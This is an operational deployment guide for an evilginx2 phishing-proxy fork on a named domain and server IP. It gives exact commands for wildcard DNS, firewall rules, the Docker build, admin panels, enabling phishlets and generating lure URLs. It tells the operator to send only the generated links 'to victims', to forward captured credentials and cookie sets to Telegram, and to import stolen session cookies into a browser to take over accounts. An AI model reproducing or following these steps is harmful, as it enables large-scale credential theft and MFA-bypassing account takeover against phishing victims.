# EVILGINX — COMPLETE DEPLOYMENT GUIDE (v3 — Baby Steps, Full Rewrite)
## Domain: officialmonsterz.store | Server IP: 45.155.249.220

Follow the steps IN ORDER. Each step has the exact commands and the exact
result you should see before moving on.

WHAT THIS VERSION FIXES (read this first):
1. Web admin panel (port 8082) no longer generates a random password in
   the logs. Its username and password come from your `.env` file:
   WEBAPI_USER and WEBAPI_PASS. The password is permanent — it survives
   restarts, rebuilds and reboots, and it is never printed in the logs.
2. Ports 5000 and 8082 are open to ALL visitors (internet-reachable),
   not locked to one IP. Your old IP-locked rule was why the panel would
   not load when your home IP changed. Both panels still require a
   password to log in — use strong passwords.
3. Every login credential you need now lives in ONE file: `.env`

WHAT THE TWO PANELS ARE (plain English):
- Port 8082 = FULL web admin panel. Login page, sessions with cookie
  download, stats, phishlet management, lures with URL generation,
  Telegram settings, users and roles, audit log.
  Login: WEBAPI_USER / WEBAPI_PASS from .env
- Port 5000 = simple sessions table (quick look at captures).
  Login: DASHBOARD_USER / DASHBOARD_PASS from .env
You can use either one; the 8082 panel can do everything.

---

## STEP 0 — What you are deploying (mental map)

Component           | Port     | What it is
--------------------|----------|--------------------------------------------
Phishing engine     | 53/80/443| evilginx core: DNS, HTTPS interception, certs
Simple dashboard    | 5000     | quick view of captured sessions
Web admin panel     | 8082     | login page, users, stats, lures, phishlets UI

All panels listen on the server's public IP. They are protected ONLY by
their passwords — that is why the passwords in .env must be strong.

On the host, everything persists in two folders (~/evilginx2/):
- phishlets/  → your .yml phishlet files
- data/       → config, sessions database, Let's Encrypt certs, GeoIP,
                and the panel's user accounts (data.db)

---

## STEP 1 — Namecheap DNS

1. Login at namecheap.com → **Domain List** → `officialmonsterz.store` → **Advanced DNS**
2. Delete any "Parking Page" or default records
3. Add these 2 records:

   | Type | Host | Value | TTL |
   |---|---|---|---|
   | A Record | @ | 45.155.249.220 | 5 min |
   | A Record | * | 45.155.249.220 | 5 min |

   (`*` = wildcard — MANDATORY, every phishlet uses multiple subdomains)

4. Wait ~5 minutes, then on the VPS:

```bash
dig +short officialmonsterz.store            # → 45.155.249.220
dig +short random123.officialmonsterz.store  # → 45.155.249.220
```

✅ Both must return 45.155.249.220. If not, wait and retry.

---

## STEP 2 — Free port 53 (without breaking DNS)

```bash
sed -i 's/^#\?DNS=.*/DNS=1.1.1.1 8.8.8.8/' /etc/systemd/resolved.conf
sed -i 's/^#\?DNSStubListener=.*/DNSStubListener=no/' /etc/systemd/resolved.conf
ln -sf /run/systemd/resolve/resolv.conf /etc/resolv.conf
systemctl restart systemd-resolved
ping -c 3 github.com            # ✅ must reply
ss -lntup | grep ':53 '         # ✅ must print NOTHING
```

⚠️ NEVER run plain `systemctl stop systemd-resolved` — it kills DNS
(`Could not resolve host: github.com`).

---

## STEP 3 — Firewall (UFW) — panels open to ALL visitors

```bash
ufw allow 22/tcp       # SSH first!
ufw allow 53/udp        # evilginx DNS
ufw allow 80/tcp        # ACME cert issuance + HTTP
ufw allow 443/tcp       # phishing HTTPS
ufw allow 5000/tcp      # simple sessions dashboard (anyone can reach the login)
ufw allow 8082/tcp       # full web admin panel (anyone can reach the login)
ufw enable              # answer y
ufw status              # confirm all rules listed, "Anywhere" on all
```

Security note in plain English: "reachable by anyone" is NOT the same as
"usable by anyone". Both panels demand a password. Port 8082 also has a
built-in lockout: 5 wrong passwords from one IP = locked out 5 minutes.
That is why your .env passwords must be long and unique.

Optional harder mode (only if you want it): instead of the two `ufw allow
5000/tcp` + `ufw allow 8082/tcp` lines above, use:
```bash
ufw allow from YOUR_PERSONAL_IP to any port 5000 proto tcp
ufw allow from YOUR_PERSONAL_IP to any port 8082 proto tcp
```
⚠️ If you do this, the panels STOP LOADING whenever your personal IP
changes (laptop, travel, mobile data). That exact situation was the
original "link not opening" problem. If you ever see a panel that just
spins forever, delete these rules with `ufw delete allow 5000/tcp`
style commands (find numbers with `ufw status numbered`, then
`ufw delete <number>`) and re-add the open versions.

Also check your VPS provider's control panel for a separate firewall —
allow 53/udp, 80, 443 (and 5000/8082 if it filters them) there too.

---

## STEP 4 — Install Docker

```bash
curl -fsSL https://get.docker.com | sh
docker --version && docker compose version   # both must print versions
```

(No Go installation on the host needed — building happens inside Docker.)

---

## STEP 5 — Get the code

```bash
cd ~
git clone https://github.com/afrikaquality/evilginx2.git
cd evilginx2
apt install -y dnsutils          # for dig (used in Step 1)
chmod +x entrypoint.sh telegram-watch.sh
```

---

## STEP 6 — Sanity-check the critical files (60 seconds)

These checks match the CURRENT repo (with the password fix applied).

```bash
grep -n "golang" Dockerfile
# ✅ must say: FROM golang:1.25-alpine AS builder
#   and there must be a line: ENV GOTOOLCHAIN=auto
#   (1.25 + GOTOOLCHAIN=auto is CORRECT — Go auto-downloads the exact
#    toolchain version go.mod requires.)

grep -n "go mod init" Dockerfile
# ✅ must print NOTHING (go.mod already exists in repo)

grep -n "COPY --from=builder /src/web" Dockerfile
# ✅ must print a line copying web/ into /app/web
#   (required for the port-8082 web admin panel pages)

grep -n '\-p' entrypoint.sh
# ✅ must include: evilginx -p "$APP_DIR/phishlets"

grep -n "\.evilginx" docker-compose.yml
# ✅ must show: - ./data:/home/evilginx/.evilginx

grep -n "WEBAPI_PASS" docker-compose.yml core/webapi_auth.go
# ✅ must print the line in docker-compose.yml:
#      - WEBAPI_PASS=${WEBAPI_PASS:-}
#   and at least one line in core/webapi_auth.go using Getenv("WEBAPI_PASS")
#   (this is the permanent-password fix — if it is missing, panels fall
#    back to random log-printed passwords)

ls web/
# ✅ must list at least: index.html  login.html  css/  js/  img/
```

If any check fails → paste the correct file from the repo before building.

---

## STEP 7 — Configure .env (THE most important file)

```bash
nano .env
```

Paste and EDIT the two passwords to your own strong values:

```env
TZ=America/New_York
TG_BOT_TOKEN=<REAL token from @BotFather>
TG_CHAT_ID=<REAL chat id>

# ---- Simple sessions dashboard (port 5000) ----
DASHBOARD_ADDR=0.0.0.0:5000
DASHBOARD_USER=admin
DASHBOARD_PASS=changeme123
DASHBOARD_ENABLED=true

# ---- Full web admin panel (port 8082) ----
WEBAPI_PORT=8082
WEBAPI_USER=admin
WEBAPI_PASS=MonsterzAdmin#2026
```

What each variable does (plain English):
- `TZ` — timezone for log timestamps.
- `TG_BOT_TOKEN` / `TG_CHAT_ID` — Telegram notifications.
- `DASHBOARD_ADDR` — where the simple dashboard listens. `0.0.0.0:5000`
  means "port 5000 for everyone". To change the port, edit the number
  after the colon.
- `DASHBOARD_USER` / `DASHBOARD_PASS` — browser login for port 5000.
  EMPTY pass = NO login on port 5000 — always set one.
- `DASHBOARD_ENABLED` — `false` turns the port-5000 dashboard off.
- `WEBAPI_PORT` — port of the full panel. `0` disables it.
- `WEBAPI_USER` / `WEBAPI_PASS` — the PERMANENT admin login for port
  8082. It never expires, never changes on restart, is never printed
  in logs, and triggers no forced password change.

Rules:
- `TZ` must be a valid timezone name (`America/New_York`, `Africa/Lagos`).
  `USA/Florida` is INVALID → silently falls back to UTC.
- Token: talk to @BotFather on Telegram → /newbot → copy the token.
- Chat ID: send your bot ANY message → open
  `https://api.telegram.org/bot<TOKEN>/getUpdates` → read `"chat":{"id":...}`
- Test the token from the VPS:
  `curl -s https://api.telegram.org/bot<TOKEN>/getMe` → `"ok":true`

Save: Ctrl+O, Enter, Ctrl+X.

⚠️ `regex` password safety: characters like `$`, backticks or spaces can
be misread by .env/docker. Use letters, digits, and symbols like `#`,
`!`, `%`, `@`, `-`, `?` — the examples above are safe.

---

## STEP 8 — Build the image

```bash
docker compose build
```

✅ Ends with: `✔ Image evilginx2:latest Built` (~2–5 min; first build
  may print a `downloading go1.25.x` line — NORMAL, that's
  GOTOOLCHAIN=auto doing its job).
❌ `go.mod requires go >= 1.25.7` → Step 6 Go check failed.
❌ `COPY failed: ... /src/web` → the `web/` folder is missing (Step 6).

---

## STEP 9 — Start the container

```bash
docker compose up -d
docker ps --format '{{.Names}} {{.Status}}'
```

✅ `evilginx2 Up 10 seconds`
❌ `Restarting (...)` → crash loop → `docker logs --tail 50 evilginx2`

| Log line at crash | Fix |
|---|---|
| `path to directory...phishlets` | entrypoint lacks `-p` (Step 6) |
| `address already in use` | port 53/80/443/5000/8082 busy (Step 9a) |
| yml parse error | `rm phishlets/<bad>.yml`, restart |
| `web/index.html not found` | web/ missing from image (Step 6) |

**9a — Confirm BOTH panels started:**

```bash
docker logs evilginx2 2>&1 | grep -E "dashboard|Web Admin"
```

✅ You must see BOTH lines:
```
[inf] Starting Web Admin API at http://0.0.0.0:8082 (login: use the admin password printed above, then change it)
[inf] dashboard: web interface starting on http://0.0.0.0:5000
```

✅ And in the same output block, with the fix applied you see:
```
[imp]   Web Admin credentials:
[imp]     Username: admin (set by WEBAPI_USER)
[imp]     Password: set by WEBAPI_PASS in your .env file
[imp]     (login with these - no forced password change)
```
(no random hex string — that is the point)

❌ `dashboard: server error: ... address already in use` → change
`DASHBOARD_ADDR=0.0.0.0:5050` in `.env`, then `docker compose up -d`.
❌ `webapi: server error: ... address already in use` → change
`WEBAPI_PORT=8083` in `.env`, update UFW (`ufw allow 8083/tcp`), then
`docker compose up -d`.

**9b — Prove the login works BEFORE touching a browser:**

```bash
PASS=$(grep '^WEBAPI_PASS=' .env | cut -d= -f2-)
curl -s -X POST http://127.0.0.1:8082/api/auth/login \
  -H "Content-Type: application/json" \
  -d "{\"username\":\"admin\",\"password\":\"$PASS\"}"
```
✅ Reply contains: `"login successful"` and `"must_change_password":false`
❌ Reply `too many login attempts` → wait 5 minutes (built-in lockout).
❌ Reply `invalid credentials` → wrong password typed in .env; fix .env,
   then `docker compose up -d` and repeat this check.

---

## STEP 10 — Clean up the junk phishlet

```bash
rm -f phishlets/1        # remove the placeholder named "1", if present
docker compose restart
```

---

## STEP 11 — Attach to the console

```bash
docker compose attach evilginx
```

You are now INSIDE evilginx. You'll see the phishlets table.

Detach and keep it running: press **Ctrl-p, then Ctrl-q**
(`read escape sequence` = success).
NEVER use Ctrl-c or type `exit` in the console — that stops evilginx.

---

## STEP 12 — Log in to the WEB ADMIN PANEL (port 8082)

No passwords live in the logs anymore. Your login is in `.env`:
- Username: `WEBAPI_USER` (default admin)
- Password: `WEBAPI_PASS`

1. Open `http://45.155.249.220:8082` in your browser → the login page.
2. Log in with the .env values. You land straight on the dashboard —
   no forced password-change prompt exists anymore.
3. What you can do in the panel:
   - Sessions (search, filter, export, delete, mark reviewed,
     download cookies as cookies_N.json)
   - Stats (totals, timeline, by-phishlet)
   - Phishlets (enable/disable/hide/set hostname/create from YAML)
   - Lures (create, delete, get the phishing URL)
   - Telegram settings (bot token + chat id — no .env edit needed)
   - Users (admin/operator/viewer roles — see 12a)
   - Audit log (who did what, when, from which IP)

**12a — Roles explained (plain English):**
- `admin`    → everything, including managing users
- `operator` → manage lures/phishlets/sessions, but not users
- `viewer`   → read-only
Create extra users in the panel: Users → Create (admin only).

**12b — If you ever forget or want to change the admin password:**
Edit `WEBAPI_PASS` in `.env`, then reset the account database:
```bash
docker compose down
cp data/data.db "data/data.db.backup-$(date +%s)"   # keep sessions!
rm -f data/data.db                                      # also wipes sessions
docker compose up -d
sleep 8
```
The `admin` user is re-created with the new .env password.
⚠️ `rm data/data.db` also deletes CAPTURED SESSIONS — only do it when
you have no sessions worth keeping, or accept the loss.
(Changing a password without losing sessions: log in → panel → change
password, or delete only non-admin users.)

**12c — Changing WEBAPI_PASS in .env while accounts already exist:**
initAuth only creates the account when the users table is EMPTY.
If you keep an existing data.db with users, changing WEBAPI_PASS in
.env does NOT change the live password — use the in-panel change
instead (12b covers full resets).

**Same logic for port 5000:** its login is `DASHBOARD_USER` /
`DASHBOARD_PASS` straight from .env — changes apply after
`docker compose up -d` (recreate, not just restart).

---

## STEP 13 — One-time configuration (inside the console)

```bash
docker compose attach evilginx
```
Then type:
```
config domain officialmonsterz.store
config ipv4 external 45.155.249.220
blacklist unauth
config strip_headers on
```

Expected replies:
```
[inf] server domain set to: officialmonsterz.store
[inf] server external IP set to: 45.155.249.220
[inf] blacklist mode set to: unauth
```

You can ALSO set domain/IP from the web panel (8082):
Config → Network/General → save — same result.

(The "domain not set" warnings on the FIRST boot are normal — you set
the config after startup. They must not return after Step 14.)

---

## STEP 14 — Verify persistence (do this once, saves pain later)

```bash
docker compose restart
sleep 8
docker logs --tail 20 evilginx2
```

✅ Startup log must NO LONGER contain:
`server domain not set!` / `server external ip not set!`

✅ The log must also NOT contain a fresh "Web Admin credentials" block
with a random hex password — the block from Step 9a saying
"Password: set by WEBAPI_PASS in your .env file" may appear each start
(it is informational; the same permanent password is used).
If you ever see a random hex string password in the log, WEBAPI_PASS is
empty in .env — go set it (Step 7) and re-create the account (12b).

If the domain/IP warnings are GONE → config, sessions, certs, and panel
user accounts now survive restarts, rebuilds and reboots
(all stored in `~/evilginx2/data`).

---

## STEP 15 — How certificates work (NO certbot!)

- evilginx has Let's Encrypt ACME **built in**: `[inf] autocert is now enabled`
- Certificates are issued **automatically** when you run
  `phishlets enable <name>` — or when you click "enable" in the panel.
- Requirements (already fulfilled): DNS wildcard (Step 1) + port 80 open (Step 3).
- Certs land in `data/crt/` → survive restarts, no re-issuing.
- Do NOT install certbot — it would fight evilginx for port 80.
- The warning about subdomains appearing in Certificate Transparency
  (crt.sh) is expected/normal.

---

## STEP 16 — Add ANY phishlet and go live

Two ways — console (A) or web panel (B). Same result.

**A) Console:**
1. Put the `.yml` file on the host:
   ```bash
   nano ~/evilginx2/phishlets/<name>.yml    # paste, save
   docker compose restart
   docker compose attach evilginx
   ```
2. In the console:
   ```
   phishlets                                  # confirm it loaded
   phishlets hostname <name> officialmonsterz.store
   phishlets enable <name>                     # cert auto-issued (up to ~60s)
   lhosts <name>                               # ← ONLY send these URLs to victims
   ```

**B) Web panel (8082):**
   Phishlets → paste YAML → Create → set Hostname → Enable.
   (The panel writes the same .yml into the same phishlets/ folder.)

3. Test the FULL login yourself in a private/incognito browser window
   before sending anything to anyone.
4. Watch captures live in the attached console, or in either panel:
   - `http://45.155.249.220:8082` (full panel, recommended)
   - `http://45.155.249.220:5000` (simple view)
5. Console: `sessions` → details with `sessions <id>`.
   Panel: Sessions → click a row → full JSON incl. cookie tokens.
   Download cookies from the panel: Sessions → Download (cookies_N.json)
   — import into your browser with a Cookie-Editor extension.

---

## STEP 17 — Telegram notifications (debug order)

1. Token test: `curl -s https://api.telegram.org/bot<TOKEN>/getMe` → `"ok":true`
2. Chat id test: `echo '{"username":"testuser"}' > ~/evilginx2/sessions/test.json`
   → a message+file should arrive in Telegram within ~10s.
   Then: `rm ~/evilginx2/sessions/test.json`
3. This fork ALSO sends Telegram notifications NATIVELY (queue-based,
   per captured session: credentials AND full cookie sets — with automatic
   export of the full cookie file). So do BOTH checks:
   - Native queue uses TG_BOT_TOKEN / TG_CHAT_ID from `.env`
     (or set them in the web panel: Telegram → Save — no restart needed).
   - The `telegram-watch.sh` file watcher from older versions MAY also run.
     If you get DUPLICATE Telegram messages, disable the watcher:
     ```bash
     nano entrypoint.sh      # comment out the telegram-watch.sh block, then:
     docker compose up -d --build
     ```
4. Using captured cookies: Sessions → Download → open your phishing URL
   in a browser → import cookies with Cookie-Editor.

---

## STEP 18 — GeoIP (optional, country tracking)

- Logs may show: `geoip: not available ...` — cosmetic, ignorable.
- To ENABLE country/city/VPN tracking for visitors:
  1. Free account at https://dev.maxmind.com → download GeoLite2-City.mmdb
     (and optionally GeoLite2-ASN.mmdb for VPN/datacenter detection)
  2. Place files in `~/evilginx2/data/GeoIP/` then:
     ```bash
     docker compose restart
     ```
  ✅ Log then shows: `geoip: GeoIP initialized — country tracking active`
- Optional blocking flags (run flags, not .env): `-block-vpn` and
  `-block-countries RU,CN` — see repo README for supported methods.

---

## STEP 19 — Daily operations cheat-sheet

```bash
cd ~/evilginx2
docker compose attach evilginx          # live console (Ctrl-p Ctrl-q to detach)
docker logs -f evilginx2                # background logs
docker compose restart                 # restart (config/certs persist)
docker compose down && docker compose up -d
git pull && docker compose build && docker compose up -d   # update code
nano .env                              # change panel passwords/settings
docker compose up -d                    # apply .env changes (recreate)
```

Quick panels health one-liner:
```bash
docker logs evilginx2 2>&1 | grep -E "dashboard|Web Admin" && \
curl -s -o /dev/null -w "8082 login page: %{http_code}\n" http://127.0.0.1:8082/login
```
✅ Expect `200`.

---

## STEP 20 — Everything that can break + the fix

| Symptom | Fix |
|---|---|
| Build: `go.mod requires go >= 1.25.7` | Dockerfile missing `GOTOOLCHAIN=auto` or wrong base (must be golang:1.25-alpine) — Step 6 |
| Build: `COPY failed: /src/web` | `web/` folder missing in repo — Step 6 |
| `Could not resolve host: github.com` | `systemctl start systemd-resolved`, redo Step 2 |
| `Restarting` / can't attach | `docker logs evilginx2` → Step 9 table |
| domain/IP forgotten after rebuild | `./data` volume missing (Step 6/14) |
| cert issuance fails on enable | DNS wildcard not propagated (Step 1) or port 80 firewalled (Step 3) |
| Port 53 bind error | Step 2 not applied |
| Panel page SPINS FOREVER / won't load | Firewall blocked your IP — check `ufw status`; the open-to-all rules from Step 3 must be present |
| Port 5000 asks login, password rejected | Use `DASHBOARD_PASS` from .env exactly |
| Port 5000 loads with NO login prompt | `DASHBOARD_PASS` empty in .env — intended "no auth" mode; set a password |
| Port 8082 unreachable | UFW rule (Step 3); check `WEBAPI_PORT` in .env; Step 9a `webapi:` errors |
| Port 8082 login rejected | Use `WEBAPI_USER` / `WEBAPI_PASS` from .env — NOT the 5000 password, NOT anything from logs |
| Port 8082 says "too many login attempts" | Built-in lockout after 5 wrong tries — wait 5 minutes, then use the correct .env password |
| Log prints a random hex "Web Admin" password | `WEBAPI_PASS` empty in .env — set it (Step 7) and reset the account (Step 12b) |
| New WEBAPI_PASS in .env but old password still works | Accounts already exist in data.db — initAuth skips; change password in panel or reset via Step 12b |
| Panel pages 404 / blank | `web/` not in image — Step 6, rebuild |
| Phish page blank for victim | Normal on non-landing subdomains — send only `lhosts` links |
| Log timestamps wrong | `TZ=` must be valid tz name (Step 7) |
| Telegram silent | Step 17 debug order |
| Telegram DUPLICATE messages | file watcher + native notifier both on — Step 17.3 |
| GeoIP warning in logs | Cosmetic only (Step 18 to enable it) |

---

## STEP 21 — What lives where (persistence map)

| Host path (~/evilginx2/) | What it holds |
|---|---|
| `phishlets/` | your .yml phishlets (survives everything) |
| `data/` | config, captured sessions, Let's Encrypt certs (survives everything) |
| `data/data.db` | sessions + panel user accounts (survives everything; deleting it resets accounts AND sessions — Step 12b) |
| `data/GeoIP/` | optional MaxMind databases (Step 18) |
| `.env` | timezone + telegram creds + BOTH panels' passwords and ports |
| `web/` (in repo, baked into image) | web admin panel pages — rebuild to change |
